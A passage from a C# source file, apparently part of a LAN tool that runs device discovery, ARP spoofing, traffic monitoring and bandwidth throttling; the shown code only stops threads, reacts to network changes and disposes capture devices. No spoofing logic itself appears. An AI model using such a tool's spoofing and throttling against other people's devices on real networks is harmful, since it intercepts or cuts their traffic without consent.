        /// Halts all active engine threads (discovery, spoofing, traffic monitoring, and listener) cleanly.
        /// </summary>
        public void StopAll()
        {
            StopDiscovery();
            StopSpoofing();
            StopTrafficMonitor();
            StopArpListener();
        }

        private void OnNetworkAvailabilityChanged(object sender, NetworkAvailabilityEventArgs e)
        {
            if (!e.IsAvailable)
            {
                HandleNetworkInterruption("Network connection lost (availability down).");
            }
        }

        private void OnNetworkAddressChanged(object sender, EventArgs e)
        {
            // Debounce: ignore events fired within 500ms of each other
            long now = Stopwatch.GetTimestamp();
            double elapsedMs = (now - Interlocked.Read(ref _lastNetworkChangeTimestamp)) * 1000.0 / Stopwatch.Frequency;
            if (elapsedMs < 500)
            {
                return;
            }
            Interlocked.Exchange(ref _lastNetworkChangeTimestamp, now);

            bool isDeviceStillActive = false;
            try
            {
                var interfaces = NetworkInterface.GetAllNetworkInterfaces();
                foreach (var nic in interfaces)
                {
                    if (nic.Name == _device?.Name || nic.Description == _device?.Description)
                    {
                        if (nic.OperationalStatus == OperationalStatus.Up)
                        {
                            var ipProps = nic.GetIPProperties();
                            foreach (var uni in ipProps.UnicastAddresses)
                            {
                                if (uni.Address.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
                                {
                                    isDeviceStillActive = true;
                                    break;
                                }
                            }
                        }
                        break;
                    }
                }
            }
            catch
            {
                isDeviceStillActive = true;
            }

            if (!isDeviceStillActive)
            {
                HandleNetworkInterruption("Monitored interface disconnected or IPv4 address revoked.");
            }
        }

        private void HandleNetworkInterruption(string reason)
        {
            try
            {
                Console.WriteLine($"[NETWORK RESILIENCE] {reason}");
                StopAll();
                OnInterfaceDisconnected?.Invoke(reason);
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[NETWORK RESILIENCE ERROR] {ex.Message}");
            }
        }

        public void Dispose()
        {
            try
            {
                NetworkChange.NetworkAvailabilityChanged -= OnNetworkAvailabilityChanged;
                NetworkChange.NetworkAddressChanged -= OnNetworkAddressChanged;
            }
            catch { }

            _isListeningArp = false;
            _isDiscovering = false;
            _isSpoofing = false;
            _isMonitoringTraffic = false;

            _arpListenerThread?.Join(TimeSpan.FromSeconds(3));
            _discoveringThread?.Join(TimeSpan.FromSeconds(3));
            _spoofingThread?.Join(TimeSpan.FromSeconds(5));
            _trafficMonitorThread?.Join(TimeSpan.FromSeconds(3));

            _arpListenerThread = null;
            _discoveringThread = null;
            _spoofingThread = null;
            _trafficMonitorThread = null;

            try { if (_trafficDevice != null && _trafficDevice.Opened) _trafficDevice.Close(); } catch { }
            _trafficDevice = null;

            try
            {
                _bandwidthThrottler?.Dispose();
                _bandwidthThrottler = null;
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[DISPOSE] Error disposing throttler: {ex.Message}");
            }

            try
            {
                if (_device != null && _device.Opened) _device.Close();
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[DISPOSE] Error closing device: {ex.Message}");
            }
        }
    }
}